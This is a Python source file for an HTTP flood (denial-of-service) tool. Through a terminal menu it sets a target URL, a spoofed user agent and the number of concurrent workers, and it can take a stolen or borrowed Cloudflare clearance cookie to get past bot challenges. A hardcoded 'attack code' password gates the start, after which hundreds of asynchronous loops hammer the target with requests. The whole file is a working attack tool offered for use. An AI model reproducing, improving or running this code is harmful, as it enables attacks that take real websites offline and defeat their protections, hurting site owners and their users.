import os
import sys
import time
import random
import asyncio
import aiohttp
import webbrowser
import tkinter as tk
from tkinter import messagebox
from collections import Counter
from yarl import URL

try:
    import curses
except:
    import windows_curses as curses

ASCII_ART = r"""
(()<>^^*++=~~~---:::::::::--~~~=++*^^><((
()<>^**+=~~--::::...~....::::--~~=++*^><))
)<>^*++=~--::......^~........::--~==+*^><<
<>^*+=~~-::........<~-.........::-~~=+*^><
>^*+=~--::........*.:(...........:--~=+*^>
^*<%@@@@@@%#+.....].:[............::-~=+*
^**^^)@@@@@@@@@@#.<.~{.............:-~~++*
*+=~-:.....{@@@@@[-...=+............:-~=+*
+=~-::.........}#@..@*}@@@@@@<:.....::-~=+
+=~-:............]..((+@@#%#.:^.....::-~=+
+=~-:...........@^:-.........#=.....::-~=+
+~-::......-.-<..............@......::-~=+
=~-::...):...............~~.........::--=+
+~-::....[...........]).............::-~=+
+=~-::...(......}]..%@[.............::-~=+
+=~-::...~{%@@@@@-..@@[:@@>.........::-~=+
+=~-::.........>@=..@@[:@@@@*......::-~=+*
*+=~-::........-(^........^<]:.....::-~=+*
*+=~-::...~--.<............~^.....::-~=+*^
^*+=~-:::.=................^~...::--~~=+*^
>^*+=~--::+-..........>^%@@@@@::::-~~=+*^>
>>^*+=~~-::)~.:-{+..<@%>@@@@@@@@@@<+*^>]@<
<>>^*+=~~--=@%}@@]::%@%*@@@@@@@@@@@@@(>>()
)<<>^*+==~~-:::>@{~-@@%)-::---~+[@@@@@%))(
())<>^^*++==~~-=@@@]~@@@---~~~==+*^^><)(]]
[]()<<>^^*++++=@@@%]>()<+~~=++**^^><))(][}
}[[]()<<>^^^**+**>>>>^*++++**^^>><)(]][{{
{}[[]())<<>>^^**+++++++****^^>><<)(]][}{{#
"""

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/119.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1"
]

config = {
    'target': None,
    'user_agent': user_agents[0],
    'concurrency': 500,
    'cf_token': None
}

def show_image_gui():
    root = tk.Tk()
    root.title("Verification")
    root.geometry("400x500")
    root.configure(bg='black')
    
    try:
        from PIL import Image, ImageTk
        import requests
        from io import BytesIO
        
        response = requests.get("https://i.postimg.cc/Y2W3YRhh/N.jpg")
        img_data = Image.open(BytesIO(response.content))
        img_data = img_data.resize((350, 350))
        photo = ImageTk.PhotoImage(img_data)
        label = tk.Label(root, image=photo, bg='black')
        label.image = photo
        label.pack(pady=20)
    except:
        label = tk.Label(root, text="[IMAGE NOT LOADED]", fg="white", bg="black", font=("Arial", 20))
        label.pack(pady=50)
    
    tk.Label(root, text="Enter Attack Code:", fg="white", bg="black", font=("Arial", 14)).pack(pady=10)
    
    entry = tk.Entry(root, font=("Arial", 14), bg="black", fg="white", insertbackground="white")
    entry.pack(pady=10)
    
    result = [False]
    
    def on_submit():
        if entry.get() == "plentyscarecrows":
            result[0] = True
            root.destroy()
        else:
            messagebox.showerror("Error", "Invalid code")
    
    btn = tk.Button(root, text="Start Attack", command=on_submit, bg="black", fg="white", font=("Arial", 14))
    btn.pack(pady=20)
    
    root.mainloop()
    return result[0]

def menu_select(stdscr, options, title="Select Option"):
    curses.curs_set(0)
    current_row = 0
    
    if 'curses' in str(type(stdscr)):
        stdscr.clear()
        stdscr.refresh()
    
    while True:
        try:
            height, width = stdscr.getmaxyx()
        except:
            height, width = 24, 80
        
        stdscr.clear()
        
        try:
            stdscr.addstr(0, 0, title, curses.A_BOLD)
        except:
            pass
        
        for idx, option in enumerate(options):
            x = 2
            y = idx + 2
            if y >= height:
                break
            if idx == current_row:
                try:
                    stdscr.attron(curses.A_REVERSE)
                    stdscr.addstr(y, x, f"> {option}")
                    stdscr.attroff(curses.A_REVERSE)
                except:
                    pass
            else:
                try:
                    stdscr.addstr(y, x, f"  {option}")
                except:
                    pass
        
        try:
            stdscr.refresh()
        except:
            pass
        
        key = stdscr.getch()
        
        if key == curses.KEY_UP and current_row > 0:
            current_row -= 1
        elif key == curses.KEY_DOWN and current_row < len(options) - 1:
            current_row += 1
        elif key == curses.KEY_ENTER or key in [10, 13]:
            return current_row, options[current_row]
        elif key == 27:
            return -1, "EXIT"

def url_menu(stdscr):
    options = ["> Set The URL/Link For The Attack", "> Back"]
    while True:
        idx, selected = menu_select(stdscr, options, "URL CONFIGURATION")
        if idx == 0:
            stdscr.clear()
            try:
                height, width = stdscr.getmaxyx()
            except:
                pass
            
            try:
                stdscr.addstr(1, 0, "Enter URL/Link: ")
                stdscr.refresh()
                
                curses.echo()
                url_input = ""
                while True:
                    key = stdscr.getch()
                    if key == 10:
                        break
                    elif key == 27:
                        url_input = ""
                        break
                    else:
                        url_input += chr(key)
                curses.noecho()
            except:
                url_input = input("Enter URL/Link: ")
            
            if url_input and url_input != "":
                if not url_input.startswith("http"):
                    url_input = "https://" + url_input
                config['target'] = url_input
            
            sub_options = ["> Check URL/Link That You Setted", "> Back"]
            while True:
                sub_idx, sub_selected = menu_select(stdscr, sub_options, "URL OPTIONS")
                if sub_idx == 0:
                    stdscr.clear()
                    try:
                        stdscr.addstr(1, 0, f"The URL/Link That You Inputted is: {config['target']}")
                        stdscr.addstr(3, 0, "> Back")
                        stdscr.refresh()
                        stdscr.getch()
                    except:
                        print(f"The URL/Link That You Inputted is: {config['target']}")
                        input("Press Enter to continue...")
                elif sub_idx == 1:
                    break
        elif idx == 1:
            break

def useragent_menu(stdscr):
    options = user_agents + ["> Check The User Agent You Selected", "> Back"]
    while True:
        idx, selected = menu_select(stdscr, options, "USER AGENT SELECTION")
        if idx < len(user_agents):
            config['user_agent'] = user_agents[idx]
        elif selected == "> Check The User Agent You Selected":
            stdscr.clear()
            try:
                stdscr.addstr(1, 0, f"The User Agent That You Selected is: {config['user_agent']}")
                stdscr.addstr(3, 0, "> Back")
                stdscr.refresh()
                stdscr.getch()
            except:
                print(f"The User Agent That You Selected is: {config['user_agent']}")
                input("Press Enter to continue...")
        elif selected == "> Back":
            break

def power_menu(stdscr):
    options = ["> Default (500)", "> Input Custom Number Of Power/Requests", "> Check The Input/Number Of Power/Requests That you Selected/Inputted", "> Back"]
    while True:
        idx, selected = menu_select(stdscr, options, "POWER CONFIGURATION")
        if idx == 0:
            config['concurrency'] = 500
        elif idx == 1:
            stdscr.clear()
            try:
                stdscr.addstr(1, 0, "Input The Number Of Power/Requests: (Type 0 To Quit)")
                stdscr.addstr(3, 0, "> Back")
                stdscr.refresh()
                
                curses.echo()
                num_input = ""
                while True:
                    key = stdscr.getch()
                    if key == 10:
                        break
                    elif key == 27:
                        num_input = "0"
                        break
                    else:
                        num_input += chr(key)
                curses.noecho()
            except:
                num_input = input("Input The Number Of Power/Requests: ")
            
            if num_input and num_input != "0":
                try:
                    config['concurrency'] = int(num_input)
                except:
                    pass
        elif idx == 2:
            stdscr.clear()
            try:
                stdscr.addstr(1, 0, f"The Number Of Power/Requests is: {config['concurrency']}")
                stdscr.addstr(3, 0, "> Back")
                stdscr.refresh()
                stdscr.getch()
            except:
                print(f"The Number Of Power/Requests is: {config['concurrency']}")
                input("Press Enter to continue...")
        elif idx == 3:
            break

def cloudfare_menu(stdscr):
    options = ["> Input The Code/Token Of The CloudFare", "> Check The Code/Token You Inputted Of CloudFare", "> None", "> Back"]
    while True:
        idx, selected = menu_select(stdscr, options, "CLOUDFARE CONFIGURATION")
        if idx == 0:
            stdscr.clear()
            try:
                stdscr.addstr(1, 0, "Input The Code/Token Of The CloudFare: (Type 0 To Quit)")
                stdscr.addstr(3, 0, "> Back")
                stdscr.refresh()
                
                curses.echo()
                token_input = ""
                while True:
                    key = stdscr.getch()
                    if key == 10:
                        break
                    elif key == 27:
                        token_input = "0"
                        break
                    else:
                        token_input += chr(key)
                curses.noecho()
            except:
                token_input = input("Input The Code/Token Of The CloudFare: ")
            
            if token_input and token_input != "0":
                config['cf_token'] = token_input
        elif idx == 1:
            stdscr.clear()
            try:
                stdscr.addstr(1, 0, f"The Code/Token You Inputted For CloudFare Bypass is: {config['cf_token']}")
                stdscr.addstr(3, 0, "> Back")
                stdscr.refresh()
                stdscr.getch()
            except:
                print(f"The Code/Token You Inputted For CloudFare Bypass is: {config['cf_token']}")
                input("Press Enter to continue...")
        elif idx == 2:
            config['cf_token'] = None
        elif idx == 3:
            break

class BrutalEngine:
    def __init__(self, target, ua, concurrency, cf_token):
        self.target = target
        self.concurrency = concurrency
        self.cf_token = cf_token
        self.ua = ua
        self.status_codes = Counter()
        self.total_sent = 0
        self.exceptions = 0
        self.start_time = None
        self.running = True

    async def attack_unit(self, session):
        while self.running:
            try:
                async with session.get(self.target, timeout=10, ssl=False) as response:
                    self.status_codes[response.status] += 1
                    self.total_sent += 1
            except:
                self.exceptions += 1
                self.total_sent += 1

    async def monitor(self):
        while self.running:
            await asyncio.sleep(1)
            if self.start_time:
                elapsed = time.time() - self.start_time
                rps = self.total_sent / elapsed if elapsed > 0 else 0
                os.system('cls' if os.name == 'nt' else 'clear')
                print(ASCII_ART)
                print("="*75)
                print(f" TARGET: {self.target}")
                print(f" WORKERS: {self.concurrency} | ELAPSED: {int(elapsed)}s | RPS: {int(rps)}")
                print("="*75)
                print(f"\n STATUS LOGS:")
                status_line = " | ".join([f"[{code}]: {count}" for code, count in sorted(self.status_codes.items())])
                print(f" {status_line if status_line else '[Asteptare raspunsuri...]'}")
                print(f" [ERORI RETELE/TIMEOUT]: {self.exceptions}")
                print("\n" + "="*75)
                print(" Press CTRL+C to stop the attack.")

    async def run(self):
        self.start_time = time.time()
        jar = aiohttp.CookieJar(unsafe=True)
        if self.cf_token:
            target_url = URL(self.target)
            jar.update_cookies({"cf_clearance": self.cf_token}, target_url)
        headers = {
            "User-Agent": self.ua,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Connection": "keep-alive",
        }
        connector = aiohttp.TCPConnector(limit=0, limit_per_host=self.concurrency, ssl=False)
        async with aiohttp.ClientSession(connector=connector, headers=headers, cookie_jar=jar) as session:
            asyncio.create_task(self.monitor())
            workers = [asyncio.create_task(self.attack_unit(session)) for _ in range(self.concurrency)]
            await asyncio.gather(*workers)

def start_attack():
    if not config['target']:
        print("No URL set. Please configure URL first.")
        return False
    
    if not show_image_gui():
        print("Attack cancelled.")
        return False
    
    engine = BrutalEngine(config['target'], config['user_agent'], config['concurrency'], config['cf_token'])
    try:
        asyncio.run(engine.run())
    except KeyboardInterrupt:
        print(f"\n\nAttack stopped. Total requests: {engine.total_sent}")
    return True

def main(stdscr):
    curses.curs_set(0)
    
    main_options = [
        "> Specify The URL/Link / Set The URL/Link",
        "> Select The User Agent Who Will Attack",
        "> Power Of Workers/Requests To Send",
        "> Bypass Through CloudFare Challenge Button With Token/Code",
        "> Start The Attack",
        "> Stop Code"
    ]
    
    while True:
        idx, selected = menu_select(stdscr, main_options, "MAIN MENU")
        
        if idx == 0:
            url_menu(stdscr)
        elif idx == 1:
            useragent_menu(stdscr)
        elif idx == 2:
            power_menu(stdscr)
        elif idx == 3:
            cloudfare_menu(stdscr)
        elif idx == 4:
            curses.endwin()
            start_attack()
            return
        elif idx == 5 or idx == -1:
            break

if __name__ == "__main__":
    curses.wrapper(main)